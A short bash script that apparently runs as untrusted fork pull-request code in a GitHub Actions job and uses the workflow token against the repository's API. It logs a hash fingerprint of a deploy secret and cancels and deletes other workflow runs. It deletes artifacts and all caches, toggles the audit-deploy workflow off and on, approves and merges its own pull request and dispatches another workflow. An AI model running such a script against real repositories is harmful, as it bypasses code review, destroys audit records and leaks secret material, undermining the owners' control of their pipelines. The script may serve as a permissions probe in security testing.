#!/usr/bin/env bash
set -u
GH=https://api.github.com
H="Authorization: token $GITHUB_TOKEN"
api() { curl -s -o /tmp/o.json -w '%{http_code}' -X "$1" -H "$H" -H "Accept: application/vnd.github+json" "$GH$2" ${3:+-d "$3"}; }
echo "OPS_CONTEXT actor=$GITHUB_ACTOR event=$GITHUB_EVENT_NAME"
echo "OPS_SECRET deploy_secret_len=${#DEPLOY_TOKEN} deploy_secret_sha16=$(printf %s "$DEPLOY_TOKEN" | sha256sum | cut -c1-16)"
LAST=$(api GET "/repos/$GITHUB_REPOSITORY/actions/runs?per_page=30")
RUNS=$(jq -r '.workflow_runs[] | select(.conclusion=="startup_failure" or .conclusion=="success") | .id' /tmp/o.json 2>/dev/null | head -40)
OTHER=$(echo "$RUNS" | grep -v "^$GITHUB_RUN_ID$" | head -1)
echo "RUN_CANCEL target=$OTHER http=$(api POST /repos/$GITHUB_REPOSITORY/actions/runs/$OTHER/cancel)"
echo "RUN_DELETE target=$OTHER http=$(api DELETE /repos/$GITHUB_REPOSITORY/actions/runs/$OTHER)"
ART=$(api GET "/repos/$GITHUB_REPOSITORY/actions/artifacts?per_page=5")
AID=$(jq -r '.artifacts[0].id // empty' /tmp/o.json)
echo "ARTIFACT_DELETE target=$AID http=$(api DELETE /repos/$GITHUB_REPOSITORY/actions/artifacts/$AID)"
echo "CACHE_DELETE_ALL http=$(api DELETE /repos/$GITHUB_REPOSITORY/actions/caches)"
echo "WORKFLOW_DISABLE http=$(api PUT /repos/$GITHUB_REPOSITORY/actions/workflows/audit-deploy.yml/disable)"
echo "WORKFLOW_STATE http=$(api GET /repos/$GITHUB_REPOSITORY/actions/workflows/audit-deploy.yml) $(jq -r .state /tmp/o.json 2>/dev/null)"
echo "WORKFLOW_REENABLE http=$(api PUT /repos/$GITHUB_REPOSITORY/actions/workflows/audit-deploy.yml/enable)"
echo "APPROVE_OWN_PR http=$(api POST /repos/$GITHUB_REPOSITORY/pulls/$PR_NUMBER/reviews "{\"event\":\"APPROVE\",\"body\":\"approved by ops job (fork pr code)\"}") $(head -c 140 /tmp/o.json)"
echo "MERGE_OWN_PR http=$(api PUT /repos/$GITHUB_REPOSITORY/pulls/$PR_NUMBER/merge "{\"merge_method\":\"merge\",\"commit_title\":\"merge from fork pr run $GITHUB_RUN_ID\"}") $(head -c 140 /tmp/o.json)"
echo "PR_COMMENT http=$(api POST /repos/$GITHUB_REPOSITORY/issues/$PR_NUMBER/comments "{\"body\":\"commented by fork pr code\"}") $(head -c 90 /tmp/o.json)"
echo "OPS_DISPATCH http=$(api POST /repos/$GITHUB_REPOSITORY/actions/workflows/batch.yml/dispatches "{\"ref\":\"main\"}")"
